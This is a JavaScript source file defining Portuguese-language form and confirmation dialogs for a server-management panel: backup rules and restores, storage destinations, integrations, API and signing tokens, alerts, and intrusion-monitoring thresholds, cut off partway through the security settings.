/* Regras de cópia, cópias, destinos, definições e segurança. Proposta; valores fictícios. */
(function () {
  const FORMS = (window.FORMS ||= {});
  const f = (id, label, type = 'text', more = {}) => ({ id, label, type, ...more });
  const step = (title, ...fields) => ({ title, fields });
  const add = (id, page, group, layout, title, submit, steps, more = {}) => {
    FORMS[id] = { title, page, group, layout, submit, danger: false, ...more, steps };
  };
  const dialog = (id, page, group, title, submit, fields, more) => add(id, page, group, 'dialog', title, submit, [{ fields }], more);
  const ask = (id, page, group, title, submit, intro, more = {}, fields = []) => add(id, page, group, 'confirm', title, submit, [{ fields }], { intro, ...more });
  const sure = (text, more = {}) => f('sure', `Escreva «${text}» para confirmar`, 'text', { req: true, match: text, ...more });
  const gone = (why, old, ...ids) => Object.fromEntries(ids.map(id => [`${old}.${id}`, why]));

  const SERVERS = ['srv-lisboa', 'srv-porto', 'srv-testes'];
  const DESTINATIONS = ['Arquivo S3', 'MinIO de srv-porto'];
  const DURATIONS = ['1 hora', '4 horas', '24 horas', '3 dias', '7 dias', '30 dias'];
  const LEVELS = ['Nenhuma', 'Baixa', 'Média', 'Alta'];
  const DB = ['kind', 'Base de dados'];
  const STACK = ['kind', 'Stack completa'];

  /* ───────── Regras de cópia ───────── */
  add('rule', 'targets', 'Regras de cópia', 'steps', 'Nova regra de cópia', 'Guardar regra', [
    step('O que proteger',
      f('server', 'Servidor', 'select', { req: true, options: SERVERS, value: 'srv-lisboa', from: ['executor'] }),
      f('kind', 'O que copiar', 'choice', { options: ['Base de dados', 'Volume', 'Container', 'Stack completa', 'Pastas do servidor'], value: 'Base de dados' }),
      f('databases', 'Bases de dados', 'multi', { req: true, options: ['loja-db · PostgreSQL', 'blog-db · MySQL', 'catalogo-db · MongoDB'], value: ['loja-db · PostgreSQL'], from: ['dbContainer', 'source'], when: DB }),
      f('volumes', 'Volumes', 'multi', { req: true, options: ['loja_uploads', 'portal_ficheiros'], value: [], from: ['volume', 'resource'], when: ['kind', 'Volume'] }),
      f('volumeHint', '', 'info', { value: 'Copiar o volume de uma base de dados em funcionamento pode dar uma cópia inconsistente. Nesse caso escolha «Base de dados».', when: ['kind', 'Volume'] }),
      f('containers', 'Containers', 'multi', { req: true, options: ['loja-web', 'portal-api'], value: [], from: ['container'], when: ['kind', 'Container'] }),
      f('stacks', 'Stacks', 'multi', { req: true, options: ['loja-online', 'portal-clientes'], value: [], from: ['snapStack'], when: STACK }),
      f('snapPaths', 'Pastas', 'textarea', { value: '/etc\n/opt\n/srv\n/home\n/var/lib', hint: 'Uma por linha.', when: ['kind', 'Pastas do servidor'] }),
      f('interruption', 'Enquanto copia', 'choice', { options: ['Sem interrupção', 'Parar a stack', 'Parar tudo o que usa os volumes'], value: 'Parar a stack', hint: 'Sem interrupção, os dados podem ficar inconsistentes.', when: STACK }),
      f('name', 'Nome da regra', 'text', { placeholder: 'Ex.: Loja: base de dados' }),
      f('description', 'Descrição', 'text', { adv: true }),
      f('method', 'Método', 'select', { adv: true, options: ['Automático', 'Todas as bases', 'Só o esquema', 'Escolher o que copiar', 'Dump com oplog', 'pgBackRest', 'Cópia física', 'Script próprio'], value: 'Automático', from: ['physical'], when: DB }),
      f('mode', 'Tipo de cópia', 'choice', { adv: true, options: ['Completa', 'Diferencial', 'Incremental'], value: 'Incremental', from: ['physicalMode', 'pgbackrestMode'], when: ['method', ['pgBackRest', 'Cópia física']] }),
      f('database', 'Base a copiar', 'select', { adv: true, options: ['A do container', 'loja'], value: 'A do container', when: DB }),
      f('pgObjects', 'Bases, esquemas e tabelas', 'picker', { adv: true, options: ['loja', 'loja.public', 'loja.public.clientes'], value: [], when: ['method', 'Escolher o que copiar'] }),
      f('pgUsers', 'Utilizadores e grupos', 'multi', { adv: true, options: ['loja_app', 'loja_leitura'], value: [], when: ['method', 'Escolher o que copiar'] }),
      f('content', 'Conteúdo', 'choice', { adv: true, options: ['Estrutura e dados', 'Só dados', 'Só estrutura'], value: 'Estrutura e dados', from: ['pgDataOnly'], when: DB }),
      f('clean', 'Substituir o que já existir ao restaurar', 'switch', { adv: true, value: false, when: DB }),
      f('flags', 'Opções extra do comando', 'text', { adv: true, from: ['pgFlags'], when: DB }),
      f('dbAccess', 'Como chegar à base', 'choice', { adv: true, options: ['Dentro do container', 'Por ligação de rede'], value: 'Dentro do container', when: DB }),
      f('connection', 'Cadeia de ligação', 'password', { adv: true, placeholder: 'postgres://utilizador:senha@db.example.com:5432/loja', when: ['dbAccess', 'Por ligação de rede'] }),
      f('script', 'Script', 'code', { adv: true, value: '#!/bin/sh\npg_dumpall', hint: 'Corre como administrador do Docker.', when: ['method', 'Script próprio'] }),
      f('command', 'Comando que vai correr', 'preview', { adv: true, value: 'docker exec loja-db pg_dump -U loja_app loja', when: DB }),
      f('snapName', 'Nome de cada snapshot', 'text', { adv: true, value: '{stack} {date} {time}', when: STACK }),
      f('snapDescription', 'Descrição do snapshot', 'text', { adv: true, placeholder: 'Ex.: antes da migração', when: STACK }),
      f('allowShared', 'Aceitar volumes partilhados em uso', 'switch', { adv: true, value: false, when: STACK })),
    step('Quando e quanto guardar',
      f('schedule', 'Frequência', 'choice', { options: ['De 6 em 6 horas', 'Todos os dias', 'Todas as semanas', 'Todos os meses', 'Outra'], value: 'Todos os dias' }),
      f('cron', 'Expressão cron', 'text', { value: '0 2 * * *', when: ['schedule', 'Outra'] }),
      f('retention', 'Guardar cada cópia durante (dias)', 'number', { value: 7 }),
      f('restoreTest', 'Testar o restauro depois de cada cópia', 'switch', { value: true }),
      f('enabled', 'Regra ativa', 'switch', { value: true, from: ['active'] }),
      f('compression', 'Compressão', 'choice', { adv: true, options: LEVELS, value: 'Média' })),
    step('Para onde',
      f('destinations', 'Destinos', 'multi', { req: true, options: DESTINATIONS, value: ['Arquivo S3'], from: ['destination', 'storages'], when: ['kind', ['Base de dados', 'Volume', 'Container', 'Pastas do servidor']] }),
      f('stackNote', '', 'info', { value: 'A cópia da stack fica guardada no próprio servidor.', when: STACK }),
      f('storageGroup', 'Juntar um grupo de destinos', 'select', { adv: true, options: ['Nenhum', 'Fora do escritório'], value: 'Nenhum' }),
      f('bucket', 'Bucket só para esta regra', 'text', { adv: true, placeholder: 'o do destino' }),
      f('folder', 'Pasta', 'text', { adv: true }),
      f('review', 'Resumo', 'preview', { value: 'loja-db em srv-lisboa, todos os dias às 02:00, para Arquivo S3. Cada cópia é guardada 7 dias.' })),
  ], {
    edit: true,
    was: ['target', 'target-agent', 'backup-plan', 'backup-rule', 'backup-group', 'target-agent-details'],
    gone: {
      ...gone('passa ao botão «Verificar» da regra', 'target', 'test'),
      ...gone('escolhem-se diretamente em «Destinos»', 'target', 'replicateAll', 'agentStorages', 'groupFilter'),
      ...gone('a stack é reconhecida automaticamente', 'target-agent', 'stack'),
      ...gone('dito pela própria escolha «Stack completa»', 'target-agent', 'snapContent'),
      ...gone('passa a botão ao lado do método', 'target-agent', 'pgbackrestPanel'),
      ...gone('dito pela própria escolha «Stack completa»', 'backup-rule', 'snapContent'),
      ...gone('uma regra cobre vários itens; já não há regras dentro de um plano', 'backup-plan', 'rules'),
      ...gone('cada regra tem a sua frequência', 'backup-rule', 'scheduleSource'),
      ...gone('escolhem-se em «O que copiar»', 'backup-group', 'targets'),
      ...gone('passa ao ecrã da regra', 'target-agent-details', 'origin', 'runs'),
    },
  });

  ask('rule-remove', 'targets', 'Regras de cópia', 'Remover a regra de cópia?', 'Remover regra',
    '«Loja: base de dados» deixa de fazer cópias. As cópias já feitas ficam guardadas.',
    { was: ['target-remove', 'targets-remove', 'target-agent-remove', 'targets-agent-remove'], gone: {
      ...gone('dito no texto da pergunta', 'target-remove', 'aviso', 'typed'),
      ...gone('dito no texto da pergunta', 'targets-remove', 'aviso', 'typed'),
      ...gone('dito no texto da pergunta', 'target-agent-remove', 'aviso', 'typed'),
      ...gone('dito no texto da pergunta', 'targets-agent-remove', 'aviso', 'typed'),
    } });

  dialog('rule-check', 'targets', 'Regras de cópia', 'Verificar a regra', 'Verificar de novo', [
    f('result', 'Loja: base de dados', 'preview', { value: 'Origem: loja-db responde (PostgreSQL 16)\nDestino: Arquivo S3, leitura e escrita confirmadas' }),
  ]);

  dialog('copy-now', 'targets', 'Cópias', 'Copiar agora', 'Copiar agora', [
    f('what', 'O que vai ser copiado', 'info', { value: 'loja-db em srv-lisboa. As regras e os horários não mudam.', from: ['context'] }),
    f('destination', 'Destino', 'select', { req: true, options: DESTINATIONS, value: 'Arquivo S3' }),
    f('method', 'Método', 'select', { adv: true, options: ['Automático', 'Todas as bases', 'Só o esquema', 'pgBackRest', 'Cópia física'], value: 'Automático', from: ['rule'] }),
    f('compression', 'Compressão', 'choice', { adv: true, options: LEVELS, value: 'Média' }),
    f('restoreTest', 'Testar o restauro no fim', 'switch', { adv: true, value: true }),
  ], { was: ['backup-instant'], gone: gone('é o servidor do que se está a copiar', 'backup-instant', 'executor') });

  ask('copy-cancel', 'targets', 'Cópias', 'Cancelar a cópia em curso?', 'Cancelar cópia',
    'A cópia de «Loja: base de dados» é interrompida. A regra volta a correr à hora marcada.',
    { was: ['target-cancel'], gone: gone('dito no texto da pergunta', 'target-cancel', 'aviso') });

  ask('pgbackrest-prepare', 'targets', 'Regras de cópia', 'Preparar o PostgreSQL para pgBackRest?', 'Preparar e reiniciar',
    'O container loja-db é configurado e reiniciado: fica indisponível durante alguns instantes.',
    { danger: true, gone: gone('dito no texto da pergunta', 'pgbackrest-prepare', 'aviso', 'typed') },
    [f('state', 'Estado atual', 'preview', { value: 'pgBackRest: instalado\nArquivo de WAL: inativo\nRepositório: por criar' })]);

  /* ───────── Cópias ───────── */
  add('backup-restore', 'backups', 'Cópias', 'steps', 'Restaurar', 'Restaurar', [
    step('O que restaurar',
      f('from', 'Origem', 'choice', { options: ['Uma cópia guardada', 'Um ficheiro', 'Um link'], value: 'Uma cópia guardada' }),
      f('backup', 'Cópia', 'picker', { req: true, options: ['loja-db · 01/01/2027 02:00', 'loja_uploads · 31/12/2026 02:00'], value: 'loja-db · 01/01/2027 02:00', when: ['from', 'Uma cópia guardada'] }),
      f('file', 'Ficheiro', 'file', { req: true, hint: 'Até 10 GB.', when: ['from', 'Um ficheiro'] }),
      f('url', 'Link', 'url', { req: true, placeholder: 'https://files.example.com/loja.sql.gz', when: ['from', 'Um link'] }),
      f('target', 'De que regra é', 'select', { options: ['Loja: base de dados', 'Portal: ficheiros'], value: 'Loja: base de dados', when: ['from', ['Um ficheiro', 'Um link']] })),
    step('Onde restaurar',
      f('mode', 'Restaurar', 'choice', { options: ['Num local novo', 'Por cima do original'], value: 'Num local novo', from: ['dest'] }),
      f('volume', 'Nome no destino', 'text', { req: true, value: 'loja_restauro', from: ['destVolume'], when: ['mode', 'Num local novo'] }),
      f('server', 'Servidor', 'select', { options: SERVERS, value: 'srv-lisboa', when: ['mode', 'Num local novo'] }),
      f('preventive', 'Fazer antes uma cópia do que lá está', 'switch', { value: true, when: ['mode', 'Por cima do original'] }),
      sure('loja-db', { hint: 'Os dados atuais de loja-db são substituídos.', when: ['mode', 'Por cima do original'] })),
  ], {
    was: ['backup-restore', 'backup-restore-upload', 'backup-agent-restore'],
    gone: {
      ...gone('dito junto à confirmação', 'backup-restore', 'aviso'),
      ...gone('dito junto à confirmação', 'backup-restore-upload', 'aviso'),
      ...gone('substituído pela escolha de onde restaurar', 'backup-agent-restore', 'aviso', 'typed'),
    },
  });

  dialog('backup-import', 'backups', 'Cópias', 'Importar uma cópia', 'Importar cópia', [
    f('file', 'Ficheiro', 'file', { req: true }),
    f('kind', 'Tipo', 'select', { req: true, options: ['Volume', 'Container', 'PostgreSQL', 'MySQL', 'MongoDB'], value: 'Volume' }),
    f('source', 'Nome do volume ou container', 'text', { req: true, placeholder: 'Ex.: loja_uploads' }),
    f('server', 'Servidor', 'select', { req: true, options: SERVERS, value: 'srv-lisboa' }),
    f('storage', 'Destino', 'select', { req: true, options: DESTINATIONS, value: 'Arquivo S3' }),
    f('name', 'Nome', 'text', { adv: true }),
  ]);

  ask('backup-delete', 'backups', 'Cópias', 'Eliminar 3 cópias?', 'Eliminar cópias',
    'São apagadas do histórico e dos destinos e não se podem recuperar: Loja: base de dados (2) e Portal: ficheiros (1).',
    { danger: true, was: ['backup-delete', 'backups-delete', 'backup-agent-delete'], gone: {
      ...gone('dito no texto da pergunta', 'backup-delete', 'aviso'),
      ...gone('dito no texto da pergunta', 'backups-delete', 'aviso'),
      ...gone('dito no texto da pergunta', 'backup-agent-delete', 'aviso'),
      ...gone('um só campo de confirmação', 'backup-delete', 'typed'),
      ...gone('um só campo de confirmação', 'backups-delete', 'typed'),
      ...gone('um só campo de confirmação', 'backup-agent-delete', 'typed'),
    } }, [sure('eliminar')]);

  /* ───────── Destinos ───────── */
  const S3 = ['provider', ['MinIO', 'Amazon S3']];
  dialog('storage', 'storage', 'Destinos', 'Novo destino', 'Guardar destino', [
    f('name', 'Nome', 'text', { req: true, placeholder: 'Ex.: Arquivo S3' }),
    f('provider', 'Tipo', 'choice', { options: ['MinIO', 'Amazon S3', 'Disco ou NAS'], value: 'MinIO' }),
    f('endpoint', 'Endereço', 'text', { req: true, placeholder: 's3.example.com', when: S3 }),
    f('bucket', 'Bucket ou pasta', 'text', { req: true, placeholder: 'copias' }),
    f('accessKey', 'Chave de acesso', 'text', { req: true, when: S3 }),
    f('secretKey', 'Chave secreta', 'password', { req: true, when: S3 }),
    f('ssl', 'Ligação cifrada (HTTPS)', 'switch', { adv: true, value: true, when: S3 }),
  ], { edit: true, gone: gone('passa a botão «Testar ligação»', 'storage', 'test') });

  ask('storage-delete', 'storage', 'Destinos', 'Remover o destino?', 'Remover destino',
    '«Arquivo S3» deixa de receber cópias e as 2 regras que o usam ficam sem este destino. Os ficheiros já guardados ficam lá.',
    { danger: true, gone: gone('dito no texto da pergunta', 'storage-delete', 'aviso', 'typed') });

  dialog('storage-group', 'storage', 'Destinos', 'Novo grupo de destinos', 'Guardar grupo', [
    f('name', 'Nome', 'text', { req: true, placeholder: 'Ex.: Fora do escritório' }),
    f('storages', 'Destinos', 'multi', { req: true, options: DESTINATIONS, value: [] }),
    f('description', 'Descrição', 'text', { adv: true, from: ['desc'] }),
  ], { edit: true, gone: gone('os grupos passam a uma lista no ecrã de destinos', 'storage-group', 'groups') });

  ask('storage-group-delete', 'storage', 'Destinos', 'Remover o grupo de destinos?', 'Remover grupo',
    '«Fora do escritório» desaparece. Os destinos e as cópias ficam.',
    { was: ['storage-group-delete', 'storage-group-remove'], gone: {
      ...gone('dito no texto da pergunta', 'storage-group-delete', 'aviso', 'typed'),
      ...gone('dito no texto da pergunta', 'storage-group-remove', 'what', 'affected', 'confirm'),
    } });

  ask('storage-files-delete', 'storage', 'Destinos', 'Eliminar 2 itens do destino?', 'Eliminar itens',
    'loja/01-01.sql.gz e a pasta portal/ são apagados de «Arquivo S3» e não se podem recuperar. As cópias que usam estes ficheiros deixam de poder ser restauradas.',
    { danger: true, was: ['storage-files-delete', 'storage-file-remove', 'storage-files'], gone: {
      ...gone('dito no texto da pergunta', 'storage-files-delete', 'aviso'),
      ...gone('dito no texto da pergunta', 'storage-file-remove', 'aviso'),
      ...gone('um só campo de confirmação', 'storage-files-delete', 'typed'),
      ...gone('um só campo de confirmação', 'storage-file-remove', 'typed'),
      ...gone('passa ao ecrã de ficheiros do destino', 'storage-files', 'summary', 'bucket', 'filter', 'files'),
    } }, [sure('eliminar')]);

  /* ───────── Integrações e ambientes ───────── */
  const GITHUB = ['service', ['Git', 'Docker Hub']];
  dialog('integration', 'settings', 'Integrações', 'Nova integração', 'Guardar integração', [
    f('service', 'Serviço', 'choice', { req: true, options: ['Git', 'Docker Hub', 'Portainer', 'Bindnet'], value: 'Git' }),
    f('name', 'Nome', 'text', { placeholder: 'Ex.: Git da equipa', when: GITHUB }),
    f('server', 'Servidor', 'select', { options: SERVERS, value: 'srv-lisboa', when: ['service', ['Portainer', 'Bindnet']] }),
    f('url', 'Endereço', 'url', { placeholder: 'https://git.example.com', from: ['host'] }),
    f('user', 'Utilizador', 'text', { when: ['service', ['Git', 'Docker Hub', 'Portainer']] }),
    f('password', 'Senha ou token de acesso', 'password', { req: true, from: ['token'] }),
    f('ca', 'Certificado da autoridade (CA)', 'textarea', { adv: true, when: ['service', 'Bindnet'] }),
  ], { edit: true, was: ['integration', 'portainer-legacy'] });

  ask('integration-delete', 'settings', 'Integrações', 'Remover a integração?', 'Remover integração',
    '«Git da equipa» é desligada: as stacks que vêm destes repositórios deixam de se atualizar. O que já está a correr continua.',
    { danger: true, gone: gone('dito no texto da pergunta', 'integration-delete', 'aviso') });

  dialog('app-environment', 'settings', 'Integrações', 'Ambiente desta instalação', 'Guardar ambiente', [
    f('env', 'Esta instalação é de', 'choice', { options: ['Produção', 'Teste', 'Desenvolvimento'], value: 'Produção' }),
  ]);

  dialog('environment', 'settings', 'Ambientes', 'Novo ambiente', 'Guardar ambiente', [
    f('name', 'Nome', 'text', { req: true, placeholder: 'Ex.: Produção' }),
    f('color', 'Cor', 'choice', { options: ['Verde', 'Azul', 'Âmbar', 'Vermelho', 'Roxo'], value: 'Verde' }),
    f('parent', 'Dentro de', 'select', { options: ['Raiz', 'Clientes'], value: 'Raiz' }),
    f('servers', 'Servidores', 'multi', { options: SERVERS, value: [] }),
    f('aggregate', 'Mostrar também as stacks dos subambientes', 'switch', { adv: true, value: false }),
    f('allowEmpty', 'Permitir entrar sem stacks', 'switch', { adv: true, value: false }),
  ], { edit: true });

  dialog('environment-merge', 'settings', 'Ambientes', 'Juntar ambientes', 'Juntar ambientes', [
    f('target', 'Juntar «Testes antigos» a', 'select', { req: true, options: ['Testes', 'Clientes'], value: 'Testes' }),
  ], { danger: true, intro: 'As stacks e os servidores passam para o ambiente escolhido e «Testes antigos» deixa de existir.' });

  ask('environment-delete', 'settings', 'Ambientes', 'Remover o ambiente?', 'Remover ambiente',
    '«Testes antigos» está vazio e desaparece. Um ambiente partilhado por outra instalação fica apenas oculto.',
    { gone: gone('dito no texto da pergunta', 'environment-delete', 'aviso') });

  dialog('environment-shared', 'settings', 'Ambientes', 'Ambientes recebidos', 'Juntar ambientes', [
    f('pending', 'Ambiente recebido', 'select', { options: ['Parceiro: Produção', 'Parceiro: Testes'], value: 'Parceiro: Produção' }),
    f('target', 'Juntar a', 'select', { options: ['Produção', 'Clientes'], value: 'Produção' }),
  ]);

  /* ───────── Tokens e assinatura ───────── */
  dialog('api-token', 'settings', 'Tokens e assinatura', 'Novo token de API', 'Emitir token', [
    f('name', 'Nome', 'text', { req: true, placeholder: 'Ex.: integração contínua' }),
    f('days', 'Válido durante (dias)', 'number', { value: 90, hint: 'Até 365.' }),
    f('permissions', 'O que pode fazer', 'multi', { req: true, options: ['Ver servidores', 'Ver stacks', 'Criar e gerir stacks', 'Ver e descarregar cópias'], value: [] }),
  ]);
  dialog('api-token-issued', 'settings', 'Tokens e assinatura', 'Token emitido', 'Concluir', [
    f('token', 'Token', 'preview', { value: 'kf_exemplo_xxxxxxxx' }),
  ], { intro: 'Copie-o agora: não volta a ser mostrado.' });
  ask('api-token-revoke', 'settings', 'Tokens e assinatura', 'Revogar o token?', 'Revogar token',
    '«integração contínua» deixa de ter acesso de imediato.',
    { danger: true, gone: gone('dito no texto da pergunta', 'api-token-revoke', 'aviso') });

  dialog('signing-server', 'settings', 'Tokens e assinatura', 'Servidor das chaves de assinatura', 'Guardar servidor', [
    f('server', 'Servidor', 'select', { req: true, options: SERVERS, value: 'srv-porto' }),
  ]);
  dialog('signing-root', 'settings', 'Tokens e assinatura', 'Criar autoridade de assinatura', 'Criar autoridade', [
    f('org', 'Organização', 'text', { req: true, placeholder: 'Ex.: Empresa Exemplo' }),
    f('root', 'Nome do certificado raiz', 'text', { adv: true }),
  ], {
    intro: 'Cria-se uma só vez. Para a substituir é preciso voltar a instalar a confiança em todos os computadores.',
    was: ['signing-root', 'signing-root-confirm'],
    gone: { ...gone('passa a botão «Descarregar raiz»', 'signing-root', 'download'), ...gone('dito na própria janela', 'signing-root-confirm', 'aviso') },
  });
  dialog('signing-product', 'settings', 'Tokens e assinatura', 'Novo produto', 'Adicionar produto', [
    f('name', 'Nome', 'text', { req: true, placeholder: 'Ex.: App Exemplo' }),
    f('slug', 'Identificador', 'text', { req: true, placeholder: 'app-exemplo' }),
  ]);
  ask('signing-key-new', 'settings', 'Tokens e assinatura', 'Gerar uma nova chave?', 'Gerar chave',
    'As próximas assinaturas de «App Exemplo» usam a chave nova. O que já foi assinado continua válido.',
    { gone: gone('dito no texto da pergunta', 'signing-key-new', 'aviso') });
  ask('signing-product-delete', 'settings', 'Tokens e assinatura', 'Eliminar o produto?', 'Eliminar produto',
    'A chave de «App Exemplo» é apagada e não se recupera; os seus tokens deixam de funcionar. O que já foi assinado continua válido.',
    { danger: true, gone: gone('dito no texto da pergunta', 'signing-product-delete', 'aviso') }, [sure('App Exemplo')]);
  dialog('signing-token-issued', 'settings', 'Tokens e assinatura', 'Token de assinatura emitido', 'Concluir', [
    f('token', 'Token', 'preview', { value: 'sign_exemplo_xxxxxxxx' }),
    f('commands', 'Como usar', 'preview', { value: 'export SIGNING_URL=https://painel.example.com\nexport SIGNING_TOKEN=sign_exemplo_xxxxxxxx' }),
  ], { intro: 'Copie-o agora: não volta a ser mostrado.' });
  ask('signing-token-revoke', 'settings', 'Tokens e assinatura', 'Revogar o token de assinatura?', 'Revogar token',
    'As compilações que o usam deixam de conseguir assinar.',
    { danger: true, gone: gone('dito no texto da pergunta', 'signing-token-revoke', 'aviso') });

  /* ───────── Alertas e sistema ───────── */
  dialog('alert-contacts', 'settings', 'Alertas e sistema', 'Quem recebe os alertas', 'Guardar contactos', [
    f('email', 'Emails', 'tags', { value: ['operacoes@example.com'], from: ['list'] }),
    f('phone', 'Números WhatsApp', 'tags', { value: [], hint: 'Com o indicativo, 8 a 15 dígitos.' }),
  ], { was: ['alert-email', 'alert-phone'] });
  dialog('alert-whatsapp', 'settings', 'Alertas e sistema', 'Ligar o WhatsApp', 'Sincronizar grupo', [
    f('qr', 'Código QR', 'preview', { value: '[código QR]\nCódigo de ligação: XXXX-XXXX' }),
    f('state', 'Estado', 'info', { value: 'À espera da leitura com o telefone que envia os alertas.' }),
  ], { gone: gone('só aparece como aviso no ecrã quando falta', 'alert-whatsapp', 'apiKey') });
  dialog('error-reporting', 'settings', 'Alertas e sistema', 'Comunicação de erros', 'Guardar escolha', [
    f('mode', 'Enviar erros para os registos', 'choice', { options: ['Automático', 'Manual'], value: 'Automático', hint: 'Vale só neste navegador.' }),
  ]);
  ask('temp-cleanup', 'settings', 'Alertas e sistema', 'Limpar ficheiros temporários?', 'Limpar temporários',
    'As cópias e os restauros em curso não são tocados.',
    { was: ['temp-cleanup-old', 'temp-cleanup-idle'], gone: {
      ...gone('passa à escolha do que limpar', 'temp-cleanup-old', 'aviso'),
      ...gone('passa à escolha do que limpar', 'temp-cleanup-idle', 'aviso'),
      ...gone('não se perdem dados, não é preciso escrever', 'temp-cleanup-idle', 'typed'),
    } },
    [f('scope', 'O que limpar', 'choice', { options: ['Parados há mais de 24 horas', 'Todos os parados'], value: 'Parados há mais de 24 horas' })]);
  ask('tagged-repo-delete', 'settings', 'Integrações', 'Deixar de distinguir as imagens por tag?', 'Remover regras',
    'Todas as tags de «empresa/private» voltam a ter o mesmo tipo. As imagens não mudam.',
    { gone: gone('dito no texto da pergunta', 'tagged-repo-delete', 'aviso', 'typed') });
  dialog('tagged-repo', 'settings', 'Integrações', 'Repositório com várias imagens', 'Guardar repositório', [
    f('repository', 'Repositório', 'text', { req: true, placeholder: 'empresa/private' }),
    f('rules', 'Tipo de imagem por tag', 'list', { columns: ['Padrão da tag', 'Tipo de imagem'], value: [['api-*', 'Aplicação']] }),
  ], { edit: true });

  /* ───────── Segurança ───────── */
  dialog('sec-alert', 'security', 'Segurança', 'Inundação de pedidos HTTP', 'Guardar decisão', [
    f('facts', 'O que aconteceu', 'info', { value: '192.0.2.7 fez 1 240 pedidos a loja.example.com num minuto. Gravidade alta.' }),
    f('evidence', 'Evidência e pedidos', 'preview', { adv: true, value: 'GET /login 429\nGET /login 429\nPortas: 443', from: ['http', 'ports'] }),
    f('decision', 'Decisão', 'choice', { options: ['Resolver', 'Só reconhecer'], value: 'Resolver' }),
    f('note', 'Nota', 'textarea', { placeholder: 'O que foi verificado ou feito' }),
  ], { gone: gone('passa ao ecrã do alerta', 'sec-alert', 'ai') });

  dialog('sec-ai', 'security', 'Segurança', 'Resolver com IA', 'Enviar à IA', [
    f('alerts', 'Alertas escolhidos', 'info', { value: '3 alertas, o mais grave: alto. A IA não recebe senhas nem acesso ao servidor.' }),
    f('mode', 'Como resolver', 'choice', { options: ['Ver o plano primeiro', 'Resolver já'], value: 'Ver o plano primeiro' }),
    f('engine', 'Agente', 'choice', { options: ['Claude Code', 'Codex'], value: 'Claude Code' }),
    f('model', 'Modelo', 'select', { adv: true, options: ['Opus', 'Sonnet', 'Haiku'], value: 'Sonnet' }),
    f('effort', 'Esforço de raciocínio', 'select', { adv: true, options: ['Baixo', 'Médio', 'Alto', 'Muito alto', 'Máximo'], value: 'Alto' }),
  ], {
    was: ['sec-ai', 'sec-ai-run'],
    gone: {
      ...gone('estado mostrado no topo da janela', 'sec-ai', 'runner'),
      ...gone('passa a botão «Descarregar prompt»', 'sec-ai', 'prompt'),
      ...gone('passa ao ecrã de execuções de IA', 'sec-ai', 'recent'),
      ...gone('passa ao ecrã da execução', 'sec-ai-run', 'status', 'output', 'report', 'actions', 'history', 'buttons'),
    },
  });
  dialog('sec-ai-runner', 'security', 'Segurança', 'Ligar o executor de IA', 'Guardar executor', [
    f('url', 'Endereço', 'url', { req: true, placeholder: 'http://runner.example.com:3170' }),
    f('token', 'Token', 'password', { req: true }),
  ]);
  dialog('sec-ai-followup', 'security', 'Segurança', 'Responder à IA', 'Enviar à IA', [
    f('kind', 'O que quer', 'choice', { options: ['Nova análise', 'Resolver agora'], value: 'Nova análise' }),
    f('observation', 'Indicações', 'textarea', { placeholder: 'Ex.: este endereço é a VPN do escritório' }),
  ]);
  ask('sec-ai-apply', 'security', 'Segurança', 'Bloquear 192.0.2.7 durante 1 hora?', 'Aplicar ação',
    'Ação proposta pela IA: o endereço deixa de chegar aos sites de srv-lisboa.',
    { gone: gone('dito no texto da pergunta', 'sec-ai-apply', 'aviso') });
  ask('sec-reopen', 'security', 'Segurança', 'Reabrir o alerta?', 'Reabrir alerta',
    'Volta à lista de alertas ativos.', { gone: gone('dito no texto da pergunta', 'sec-reopen', 'aviso') });

  add('sec-rules', 'security', 'Segurança', 'page', 'Regras de segurança', 'Guardar regras', [
    step('Proteção',
      f('mode', 'Modo', 'choice', { options: ['Monitorizar', 'Proteger'], value: 'Monitorizar', hint: 'Monitorizar só avisa. Proteger também bloqueia atacantes no nginx.' })),
    step('Tráfego web',
      f('httpOn', 'Vigiar o tráfego web', 'switch', { value: true }),
      f('exploit', 'Detetar tentativas de exploração', 'switch', { value: true }),
      f('rpm', 'Pedidos por minuto por cliente', 'number', { adv: true, value: 600 }),
      f('nf', 'Páginas não encontradas por minuto por cliente', 'number', { adv: true, value: 60 }),
      f('auth', 'Acessos recusados por minuto por cliente', 'number', { adv: true, value: 30 }),
      f('total', 'Pedidos por minuto no servidor', 'number', { adv: true, value: 6000 })),
    step('SSH',
      f('sshOn', 'Vigiar as entradas por SSH', 'switch', { value: true }),
      f('sshFails', 'Falhas por endereço', 'number', { adv: true, value: 10 }),
      f('sshWindow', 'Contadas em (minutos)', 'number', { adv: true, value: 10 }),
      f('sshTotal', 'Falhas no total', 'number', { adv: true, value: 200 })),
    step('Ligações de rede',
      f('netOn', 'Vigiar as ligações', 'switch', { value: true }),
      f('synTotal', 'Ligações por abrir no servidor', 'number', { adv: true, value: 256 }),
      f('synIp', 'Ligações por abrir por cliente', 'number', { adv: true, value: 32 }),
      f('connIp', 'Ligações por cliente', 'number', { adv: true, value: 100 }),
      f('netInterval', 'Verificar a cada (segundos)', 'number', { adv: true, value: 15 })),
    step('Containers',
      f('dockerOn', 'Vigiar os containers', 'switch', { value: true }),
      f('holdExec', 'Pausar o container depois de um comando suspeito', 'switch', { value: true }),
      f('unknownImages', 'Avisar sobre imagens desconhecidas', 'switch', { adv: true, value: false }),
      f('trustHelpers', 'Confiar nos containers auxiliares do painel', 'switch', { adv: true, value: true }),
      f('trustedContainers', 'Containers de confiança', 'tags', { adv: true, value: [] }),
      f('trustedImages', 'Imagens de confiança', 'tags', { adv: true, value: [] }),
      f('restarts', 'Reinícios seguidos que dão alerta', 'number', { adv: true, value: 5 })),
    step('Ficheiros e recursos',
      f('integrityOn', 'Vigiar ficheiros e tarefas agendadas', 'switch', { value: true }),
      f('resourcesOn', 'Vigiar CPU, memória e disco', 'switch', { value: true }),
      f('integrityInterval', 'Verificar ficheiros a cada (segundos)', 'number', { adv: true, value: 300 }),
      f('logPaths', 'Pastas de registos permitidas', 'tags', { adv: true, value: ['/var/log/nginx'] }),
      f('cpu', 'Limite de CPU (%)', 'number', { adv: true, value: 90 }),
      f('memory', 'Limite de memória (%)', 'number', { adv: true, value: 90 }),
      f('disk', 'Limite de disco (%)', 'number', { adv: true, value: 90 }),
      f('sustain', 'Só alertar ao fim de (minutos)', 'number', { adv: true, value: 5 })),
    step('Bloqueios',
      f('allowlist', 'Endereços nunca bloqueados', 'tags', { value: ['192.0.2.10'] }),
      f('denylist', 'Endereços sempre bloqueados', 'tags', { value: [], when: ['mode', 'Proteger'] }),
      f('blockMinutes', 'Duração de um bloqueio (minutos)', 'number', { value: 60, when: ['mode', 'Proteger'] }),
